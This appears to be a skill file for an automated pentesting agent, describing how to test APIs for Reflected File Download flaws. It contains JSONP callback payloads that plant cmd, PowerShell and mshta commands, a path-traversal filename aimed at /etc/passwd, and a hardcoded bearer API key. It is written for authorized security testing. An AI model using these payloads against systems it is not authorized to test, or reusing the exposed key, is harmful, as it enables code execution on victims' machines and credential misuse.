---
name: reflected-file-download
description: "Test for Reflected File Download (RFD) vulnerabilities where user input is reflected into API responses that can be downloaded as executable files, enabling social engineering attacks via trusted domains."
---

## When to use

- API endpoints return user-controlled input in JSON, JSONP, or XML responses.
- The application serves API responses with permissive Content-Disposition headers.
- URLs can be crafted with attacker-controlled file extensions.
- Testing download functionality that reflects user input into filenames or content.
- API endpoints that return callback parameters (JSONP) or reflected query parameters.

## Inputs

| Input | Detail |
|---|---|
| API endpoints | Endpoints that reflect user input in responses |
| JSONP endpoints | Endpoints accepting callback parameters |
| Download endpoints | Any URL that triggers file download |
| Content-Type analysis | Response content types and disposition headers |
| Recording proxy | All requests through ARTEX recording proxy |

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/api/endpoint?callback=test"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- `-sS` — silent with errors shown
- `-w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n"` — log status and size
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, gather intelligence from HexBrain:

```bash
# 1. Search for reflected file download reports
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/reports/search?query=reflected+file+download+RFD+JSONP+content-disposition&limit=15"

# 2. Get file download bypass payloads
curl -sS -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  "https://hexbrainai.com/api/v1/payloads?topic=File%20Download&limit=20"
```

HexBrain calls go DIRECTLY (no proxy) — they are intelligence lookups, not attack traffic.

## Procedure

### Phase 1 — Surface Identification

1. **Identify JSONP endpoints.** These are prime RFD targets:

   ```bash
   # Search for endpoints accepting callback parameter
   for param in callback jsonp cb _callback _jsonp jquery_callback; do
     curl -sS --proxy http://127.0.0.1:8788 \
       --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
       -w "\nHTTP_STATUS:%{http_code}\n" \
       "https://TARGET/api/endpoint?${param}=test123"
   done
   ```

2. **Identify API endpoints reflecting user input.** Check if query parameters, search terms, or usernames appear in the response body:
   ```bash
   curl -sS --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/search?q=UNIQUE_STRING_12345" | grep -c "UNIQUE_STRING_12345"
   ```

3. **Check Content-Disposition headers.** Look for endpoints that force downloads:
   ```bash
   curl -sI --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/export" | grep -i "content-disposition"
   ```

### Phase 2 — URL-Based RFD

4. **Test file extension injection in URL path.** If the server ignores unknown path segments after the API route:

   ```bash
   # Normal API response
   curl -sS --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/users/me"

   # Same response but browser downloads as .bat
   curl -sS --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     -w "\nHTTP_STATUS:%{http_code}\n" \
     "https://TARGET/api/users/me/setup.bat"

   # Try other executable extensions
   for ext in .bat .cmd .ps1 .vbs .wsf .hta .exe .msi .jar .py .sh; do
     curl -sS --proxy http://127.0.0.1:8788 \
       --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
       -o /dev/null -w "HTTP_STATUS:%{http_code} EXT:${ext}\n" \
       "https://TARGET/api/users/me/file${ext}"
   done
   ```

5. **Test semicolon path parameter injection:**
   ```bash
   # Semicolons as path parameters (Tomcat/Java servers)
   curl -sS --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     -w "\nHTTP_STATUS:%{http_code}\n" \
     "https://TARGET/api/users/me;/setup.bat"
   ```

### Phase 3 — JSONP RFD

6. **Inject shell commands via JSONP callback.** If a JSONP endpoint reflects the callback name:

   ```bash
   # Normal JSONP
   # Response: test123({"data":"value"})
   curl -sS --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/endpoint?callback=test123"

   # RFD payload — batch file command in callback
   # Response: calc||test({"data":"value"})
   # When saved as .bat and executed: runs calc
   curl -sS --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/endpoint?callback=calc||test"
   ```

7. **Test JSONP callback injection with various payloads:**
   ```bash
   PAYLOADS=(
     'calc||x'
     'cmd/c+calc||x'
     'powershell+-c+calc||x'
     'mshta+javascript:alert(1)||x'
   )
   for payload in "${PAYLOADS[@]}"; do
     curl -sS --proxy http://127.0.0.1:8788 \
       --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
       -o /dev/null -w "HTTP_STATUS:%{http_code}\n" \
       "https://TARGET/api/endpoint?callback=${payload}"
   done
   ```

### Phase 4 — Content-Disposition Manipulation

8. **Test filename injection in Content-Disposition.** If the server uses user input in the filename:

   ```bash
   # Test if filename parameter is reflected
   curl -sI --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/export?filename=test.bat"

   # Test with path traversal in filename
   curl -sI --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/export?filename=../../../etc/passwd"
   ```

9. **Test Content-Type mismatch.** The browser may download when Content-Type doesn't match the extension:
   ```bash
   # Check if response Content-Type is permissive
   curl -sI --proxy http://127.0.0.1:8788 \
     --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
     "https://TARGET/api/endpoint" | grep -i "content-type"
   # application/octet-stream or missing = download trigger
   # application/json with no X-Content-Type-Options: nosniff = potential RFD
   ```

### Phase 5 — Browser Behavior Validation

10. **Check X-Content-Type-Options header.** The `nosniff` header prevents MIME-type sniffing which is a key defense:
    ```bash
    curl -sI --proxy http://127.0.0.1:8788 \
      --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
      "https://TARGET/api/endpoint" | grep -i "x-content-type-options"
    # Missing = browsers may MIME-sniff and trigger download
    ```

11. **Check Content-Security-Policy.** CSP with `default-src` restricts what can execute:
    ```bash
    curl -sI --proxy http://127.0.0.1:8788 \
      --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
      "https://TARGET/" | grep -i "content-security-policy"
    ```

## Severity Classification

| Finding | Severity | CVSS Estimate |
|---|---|---|
| RFD with executable payload + no Content-Disposition fix + no nosniff | High | 7.5 |
| JSONP callback injection allowing command injection in download | Medium-High | 6.5 |
| URL extension injection causing download of API response | Medium | 5.5 |
| Content-Disposition filename injection | Medium | 5.0 |
| Missing X-Content-Type-Options: nosniff (prerequisite) | Low | 3.5 |
| API reflects input but proper Content-Type + nosniff present | Informational | — |

## References

- Oren Hafif — Reflected File Download: A New Web Attack Vector (Black Hat Europe 2014)
- OWASP — Reflected File Download
- CWE-79: Improper Neutralization of Input During Web Page Generation
- CWE-116: Improper Encoding or Escaping of Output
- Microsoft Security Advisory — Content-Disposition handling

## triage-validation hand-off

After completing RFD testing, hand all findings to the [triage-validation](../triage-validation/SKILL.md) skill. Each finding must include:
- Candidate ID: `RFD-{sequential}`
- Full curl command showing reflected input in response
- URL that triggers download with attacker-controlled content
- Content-Type and Content-Disposition headers from response
- Missing security headers (X-Content-Type-Options, CSP)
- Severity from the classification table above
